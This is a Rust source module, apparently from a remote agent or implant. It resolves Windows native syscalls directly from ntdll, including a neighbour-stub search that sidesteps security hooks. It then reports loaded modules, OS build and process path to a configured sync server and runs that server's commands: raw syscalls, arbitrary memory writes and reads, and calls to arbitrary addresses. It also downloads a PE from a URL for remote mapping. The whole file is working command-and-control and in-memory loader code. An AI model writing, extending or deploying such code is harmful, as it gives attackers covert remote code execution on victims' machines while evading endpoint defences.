#![allow(static_mut_refs)]

use crate::cfg::AgentConfig;
use crate::sync::heartbeat_tick;
use crate::util::json_escape;

const SMAP_MAX_ARGS: i32 = 16;

fn rd16(p: &[u8]) -> u16 {
    u16::from_le_bytes([p[0], p[1]])
}
fn rd32(p: &[u8]) -> u32 {
    u32::from_le_bytes([p[0], p[1], p[2], p[3]])
}
fn rd64(p: &[u8]) -> u64 {
    u64::from_le_bytes(p[..8].try_into().unwrap_or([0; 8]))
}
fn put16(b: &mut Vec<u8>, v: u16) {
    b.extend_from_slice(&v.to_le_bytes());
}
fn put32(b: &mut Vec<u8>, v: u32) {
    b.extend_from_slice(&v.to_le_bytes());
}
fn put64(b: &mut Vec<u8>, v: u64) {
    b.extend_from_slice(&v.to_le_bytes());
}

fn fnv1a32(s: &str) -> u32 {
    let mut h = 2166136261u32;
    for &c in s.as_bytes() {
        h ^= c as u32;
        h = h.wrapping_mul(16777619);
    }
    h
}

#[derive(Clone)]
struct SmapMod {
    name: String,
    base: u64,
    size: u64,
}

static mut SYS_FN: [*const u8; 1024] = [std::ptr::null(); 1024];
static mut TERM_THREAD: *const u8 = std::ptr::null();
static mut MAIN_TID: u64 = 0;

unsafe fn peb() -> *const u8 {
    let p: *const u8;
    core::arch::asm!("mov {}, gs:[0x60]", out(reg) p);
    p
}

unsafe fn collect_modules() -> Vec<SmapMod> {
    let mut out = Vec::new();
    let peb = peb();
    if peb.is_null() {
        return out;
    }
    let ldr = *(peb.add(0x18) as *const *const u8);
    if ldr.is_null() {
        return out;
    }
    let head = ldr.add(0x10);
    let mut e = *(head as *const *const u8);
    for _ in 0..512 {
        if e == head {
            break;
        }
        let dll_base = *(e.add(0x30) as *const u64);
        let size = *(e.add(0x40) as *const u32) as u64;
        let name_len = *(e.add(0x58) as *const u16) as usize;
        let name_buf = *(e.add(0x60) as *const *const u16);
        if dll_base == 0 || name_buf.is_null() {
            e = *(e as *const *const u8);
            continue;
        }
        let n = (name_len / 2).min(63);
        let mut name = String::new();
        for i in 0..n {
            let c = *name_buf.add(i);
            name.push(if c < 128 { c as u8 as char } else { '?' });
        }
        out.push(SmapMod {
            name: name.to_ascii_lowercase(),
            base: dll_base,
            size,
        });
        e = *(e as *const *const u8);
    }
    out
}

fn resolve_in_module(base: u64, fname: &str) -> u64 {
    unsafe {
        let dos = base as *const u8;
        if dos.is_null() || *dos != b'M' || *dos.add(1) != b'Z' {
            return 0;
        }
        let lfanew = *(dos.add(0x3C) as *const u32) as u64;
        let nt = base + lfanew;
        if *(nt as *const u32) != 0x00004550 {
            return 0;
        }
        let exp_rva = *((nt + 24 + 112) as *const u32) as u64;
        let exp_sz = *((nt + 24 + 116) as *const u32) as u64;
        if exp_rva == 0 || exp_sz == 0 {
            return 0;
        }
        let exp = base + exp_rva;
        let nnames = *((exp + 24) as *const u32);
        let names = base + *((exp + 32) as *const u32) as u64;
        let ords = base + *((exp + 36) as *const u32) as u64;
        let funcs = base + *((exp + 28) as *const u32) as u64;
        for i in 0..nnames {
            let nrva = *((names + (i as u64) * 4) as *const u32) as u64;
            let nptr = (base + nrva) as *const i8;
            let mut s = String::new();
            let mut p = nptr;
            while !p.is_null() && *p != 0 && s.len() < 128 {
                s.push(*p as u8 as char);
                p = p.add(1);
            }
            if s == fname {
                let ord = *((ords + (i as u64) * 2) as *const u16) as u64;
                let frva = *((funcs + ord * 4) as *const u32) as u64;
                return base + frva;
            }
        }
        0
    }
}

fn extract_ssn_raw(p: *const u8) -> i32 {
    unsafe {
        if *p == 0x4C && *p.add(1) == 0x8B && *p.add(2) == 0xD1 && *p.add(3) == 0xB8 {
            return *(p.add(4) as *const u32) as i32;
        }
        for i in 0..24 {
            if *p.add(i) != 0xB8 {
                continue;
            }
            for j in (i + 5)..40 {
                if *p.add(j) == 0x0F && *p.add(j + 1) == 0x05 {
                    return *(p.add(i + 1) as *const u32) as i32;
                }
            }
        }
    }
    -1
}

fn extract_ssn(p: *const u8) -> i32 {
    let s = extract_ssn_raw(p);
    if s >= 0 {
        return s;
    }
    unsafe {
        if *p == 0xE9 || *p == 0xFF {
            for d in 1..16 {
                let up = extract_ssn_raw(p.add(d * 32));
                if up >= 0 {
                    return up - d as i32;
                }
                let dn = extract_ssn_raw(p.sub(d * 32));
                if dn >= 0 {
                    return dn + d as i32;
                }
            }
        }
    }
    -1
}

fn ssn_of(mods: &[SmapMod], name: &str) -> Option<u16> {
    let ntdll = mods.iter().find(|m| m.name == "ntdll.dll")?;
    let addr = resolve_in_module(ntdll.base, name);
    if addr == 0 {
        return None;
    }
    let ssn = extract_ssn(addr as *const u8);
    if !(0..=0xFFFF).contains(&ssn) {
        return None;
    }
    unsafe {
        if (ssn as usize) < 1024 {
            SYS_FN[ssn as usize] = addr as *const u8;
        }
        if name == "NtTerminateThread" {
            TERM_THREAD = addr as *const u8;
        }
    }
    Some(ssn as u16)
}

unsafe fn dispatch_fn(fnp: *const u8, argc: i32, a: &[u64; 16]) -> u64 {
    if fnp.is_null() {
        return 0xC0000001;
    }
    type F0 = unsafe extern "system" fn() -> u64;
    type F1 = unsafe extern "system" fn(u64) -> u64;
    type F2 = unsafe extern "system" fn(u64, u64) -> u64;
    type F3 = unsafe extern "system" fn(u64, u64, u64) -> u64;
    type F4 = unsafe extern "system" fn(u64, u64, u64, u64) -> u64;
    type F5 = unsafe extern "system" fn(u64, u64, u64, u64, u64) -> u64;
    type F6 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64) -> u64;
    type F7 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64, u64) -> u64;
    type F8 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64, u64, u64) -> u64;
    type F9 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64, u64, u64, u64) -> u64;
    type F10 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64, u64, u64, u64, u64) -> u64;
    type F11 = unsafe extern "system" fn(u64, u64, u64, u64, u64, u64, u64, u64, u64, u64, u64) -> u64;
    match argc {
        0 => std::mem::transmute::<_, F0>(fnp)(),
        1 => std::mem::transmute::<_, F1>(fnp)(a[0]),
        2 => std::mem::transmute::<_, F2>(fnp)(a[0], a[1]),
        3 => std::mem::transmute::<_, F3>(fnp)(a[0], a[1], a[2]),
        4 => std::mem::transmute::<_, F4>(fnp)(a[0], a[1], a[2], a[3]),
        5 => std::mem::transmute::<_, F5>(fnp)(a[0], a[1], a[2], a[3], a[4]),
        6 => std::mem::transmute::<_, F6>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5]),
        7 => std::mem::transmute::<_, F7>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5], a[6]),
        8 => std::mem::transmute::<_, F8>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7]),
        9 => std::mem::transmute::<_, F9>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8]),
        10 => std::mem::transmute::<_, F10>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8], a[9]),
        11 => std::mem::transmute::<_, F11>(fnp)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8], a[9], a[10]),
        _ => 0xC0000001,
    }
}

unsafe fn dispatch_ssn(ssn: u16, argc: i32, a: &[u64; 16]) -> u64 {
    let fnp = if (ssn as usize) < 1024 { SYS_FN[ssn as usize] } else { std::ptr::null() };
    if !fnp.is_null() {
        return dispatch_fn(fnp, argc, a);
    }
    0xC0000001
}

fn parse_args(p: &[u8], off0: usize, argc: i32, args: &mut [u64; 16], slots: &mut [u64; 8]) -> Option<i32> {
    let mut off = off0;
    let mut ninout = 0i32;
    for i in 0..argc as usize {
        if off + 9 > p.len() {
            return None;
        }
        let kind = p[off];
        let imm = rd64(&p[off + 1..]);
        off += 9;
        if kind == 0 {
            args[i] = imm;
        } else if kind == 1 {
            slots[ninout as usize] = imm;
            args[i] = &mut slots[ninout as usize] as *mut u64 as u64;
            ninout += 1;
        } else {
            return None;
        }
    }
    Some(ninout)
}

fn build_result(id: u32, status: u32, retval: u64, inout: &[u64], blob: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    put32(&mut out, id);
    put32(&mut out, status);
    put64(&mut out, retval);
    put16(&mut out, inout.len() as u16);
    for v in inout {
        put64(&mut out, *v);
    }
    put32(&mut out, blob.len() as u32);
    out.extend_from_slice(blob);
    out
}

fn parse_frame(resp: &[u8]) -> Option<(u8, Vec<u8>)> {
    if resp.len() < 5 {
        return None;
    }
    let n = rd32(resp) as usize;
    if n < 1 || n > (8 << 20) || 4 + n > resp.len() {
        return None;
    }
    Some((resp[4], resp[5..4 + n].to_vec()))
}

fn smap_post(cfg: &AgentConfig, job_id: &str, kind: char, payload: &[u8]) -> Option<Vec<u8>> {
    let mut body = format!("M {} {} {kind}\n", cfg.agent_id, job_id).into_bytes();
    body.extend_from_slice(payload);
    crate::http::post_raw(&cfg.sync_url, "application/octet-stream", &body)
}

fn build_hello() -> Vec<u8> {
    unsafe {
        SYS_FN = [std::ptr::null(); 1024];
        TERM_THREAD = std::ptr::null();
    }
    let mods = unsafe { collect_modules() };
    const NT: &[&str] = &[
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtFreeVirtualMemory",
        "NtCreateSection",
        "NtMapViewOfSection",
        "NtClose",
        "NtCreateFile",
        "NtWriteFile",
        "NtCreateThreadEx",
        "NtWaitForSingleObject",
        "NtTerminateThread",
    ];
    let mut ssns: Vec<(u32, u16)> = Vec::new();
    for name in NT {
        if let Some(ssn) = ssn_of(&mods, name) {
            ssns.push((fnv1a32(name), ssn));
        }
    }
    let (build, major, minor) = unsafe {
        let kusd = 0x7FFE0000u64 as *const u8;
        (
            *(kusd.add(0x260) as *const u16) as u32,
            *(kusd.add(0x26C) as *const u32),
            *(kusd.add(0x270) as *const u32),
        )
    };
    let path = unsafe {
        let peb = peb();
        let mut path = String::new();
        if !peb.is_null() {
            let pp = *(peb.add(0x20) as *const *const u8);
            if !pp.is_null() {
                let len = *(pp.add(0x60) as *const u16) as usize;
                let buf = *(pp.add(0x68) as *const *const u16);
                if !buf.is_null() && len > 0 {
                    let n = (len / 2).min(255);
                    for i in 0..n {
                        let c = *buf.add(i);
                        path.push(if c < 128 { c as u8 as char } else { '?' });
                    }
                }
            }
        }
        path
    };
    let mut p = Vec::new();
    put32(&mut p, 0x3150414D);
    put16(&mut p, 1);
    put16(&mut p, 2);
    put32(&mut p, build);
    put32(&mut p, major);
    put32(&mut p, minor);
    put64(&mut p, 0);
    put16(&mut p, ssns.len() as u16);
    for (h, s) in &ssns {
        put32(&mut p, *h);
        put16(&mut p, *s);
    }
    put16(&mut p, mods.len() as u16);
    for m in &mods {
        let nl = m.name.len().min(255);
        p.push(nl as u8);
        p.extend_from_slice(&m.name.as_bytes()[..nl]);
        put64(&mut p, m.base);
        put64(&mut p, m.size);
    }
    let pl = path.len().min(255);
    put16(&mut p, pl as u16);
    p.extend_from_slice(&path.as_bytes()[..pl]);
    p
}

fn handle_syscall(p: &[u8]) -> Option<Vec<u8>> {
    if p.len() < 8 {
        return None;
    }
    let id = rd32(p);
    let ssn = rd16(&p[4..]);
    let argc = p[6] as i32;
    if argc < 0 || argc > SMAP_MAX_ARGS {
        return None;
    }
    let mut slots = [0u64; 8];
    let mut args = [0u64; 16];
    let Some(ninout) = parse_args(p, 8, argc, &mut args, &mut slots) else {
        return Some(build_result(id, 0xC0000001, 0, &[], &[]));
    };
    let ret = unsafe { dispatch_ssn(ssn, argc, &args) };
    Some(build_result(id, ret as u32, ret, &slots[..ninout as usize], &[]))
}

fn handle_call(p: &[u8]) -> Option<Vec<u8>> {
    if p.len() < 14 {
        return None;
    }
    let id = rd32(p);
    let entry = rd64(&p[4..]);
    let argc = p[12] as i32;
    if argc < 0 || argc > SMAP_MAX_ARGS {
        return None;
    }
    let mut slots = [0u64; 8];
    let mut args = [0u64; 16];
    let Some(ninout) = parse_args(p, 14, argc, &mut args, &mut slots) else {
        return Some(build_result(id, 0xC0000001, 0, &[], &[]));
    };
    let ret = unsafe { dispatch_fn(entry as *const u8, argc, &args) };
    Some(build_result(id, 0, ret, &slots[..ninout as usize], &[]))
}

fn handle_memcpy(p: &[u8]) -> Option<Vec<u8>> {
    if p.len() < 16 {
        return None;
    }
    let id = rd32(p);
    let dest = rd64(&p[4..]);
    let len = rd32(&p[12..]) as usize;
    if p.len() < 16 + len {
        return None;
    }
    unsafe {
        std::ptr::copy_nonoverlapping(p.as_ptr().add(16), dest as *mut u8, len);
    }
    Some(build_result(id, 0, 0, &[], &[]))
}

fn handle_memread(p: &[u8]) -> Option<Vec<u8>> {
    if p.len() < 16 {
        return None;
    }
    let id = rd32(p);
    let src = rd64(&p[4..]);
    let len = rd32(&p[12..]) as usize;
    if len > (4 << 20) {
        return None;
    }
    let mut blob = vec![0u8; len];
    if len > 0 {
        unsafe {
            std::ptr::copy_nonoverlapping(src as *const u8, blob.as_mut_ptr(), len);
        }
    }
    Some(build_result(id, 0, 0, &[], &blob))
}

fn smap_err(payload: &[u8], fallback: &str) -> String {
    let mut msg = fallback.to_string();
    if payload.len() >= 6 {
        let ml = rd16(&payload[4..]) as usize;
        if ml > 0 && 6 + ml <= payload.len() {
            msg = String::from_utf8_lossy(&payload[6..6 + ml]).into_owned();
        }
    }
    format!("{{\"ok\":0,\"error\":\"{}\"}}", json_escape(&msg))
}

pub fn smap_run(cfg: &AgentConfig, job_id: &str, url: &str) -> String {
    unsafe {
        core::arch::asm!("mov {}, gs:[0x48]", out(reg) MAIN_TID);
    }
    if cfg.agent_id.is_empty() || job_id.is_empty() || cfg.sync_url.is_empty() {
        return "{\"ok\":0,\"error\":\"smap\"}".into();
    }
    if !url.is_empty() {
        let pe = match crate::exec::fetch_pe(url) {
            Ok(p) => p,
            Err(e) => return format!("{{\"ok\":0,\"error\":\"{}\"}}", if e.is_empty() { "dl" } else { &e }),
        };
        let Some(resp) = smap_post(cfg, job_id, 'p', &pe) else {
            return "{\"ok\":0,\"error\":\"peup\"}".into();
        };
        let Some((t0, p0)) = parse_frame(&resp) else {
            return "{\"ok\":0,\"error\":\"frame\"}".into();
        };
        if t0 == 16 {
            return smap_err(&p0, "pe");
        }
        if t0 != 17 {
            return "{\"ok\":0,\"error\":\"ack\"}".into();
        }
    }
    let hello = build_hello();
    let Some(mut resp) = smap_post(cfg, job_id, 'h', &hello) else {
        return "{\"ok\":0,\"error\":\"hello\"}".into();
    };
    let mut base = String::from("0");
    for _ in 0..4000 {
        heartbeat_tick();
        let Some((typ, payload)) = parse_frame(&resp) else {
            return "{\"ok\":0,\"error\":\"frame\"}".into();
        };
        if typ == 15 {
            return format!("{{\"ok\":1,\"op\":\"smap\",\"base\":\"{base}\"}}");
        }
        if typ == 16 {
            return smap_err(&payload, "smap");
        }
        let result = match typ {
            10 => handle_syscall(&payload),
            11 => {
                if payload.len() >= 16 {
                    let addr = rd64(&payload[4..]);
                    if base == "0" {
                        base = format!("0x{addr:x}");
                    }
                }
                handle_memcpy(&payload)
            }
            12 => handle_memread(&payload),
            14 => handle_call(&payload),
            _ => return "{\"ok\":0,\"error\":\"type\"}".into(),
        };
        let Some(result) = result else {
            return "{\"ok\":0,\"error\":\"io\"}".into();
        };
        match smap_post(cfg, job_id, 'r', &result) {
            Some(r) => resp = r,
            None => return "{\"ok\":0,\"error\":\"io\"}".into(),
        }
    }
    "{\"ok\":0,\"error\":\"loop\"}".into()
}
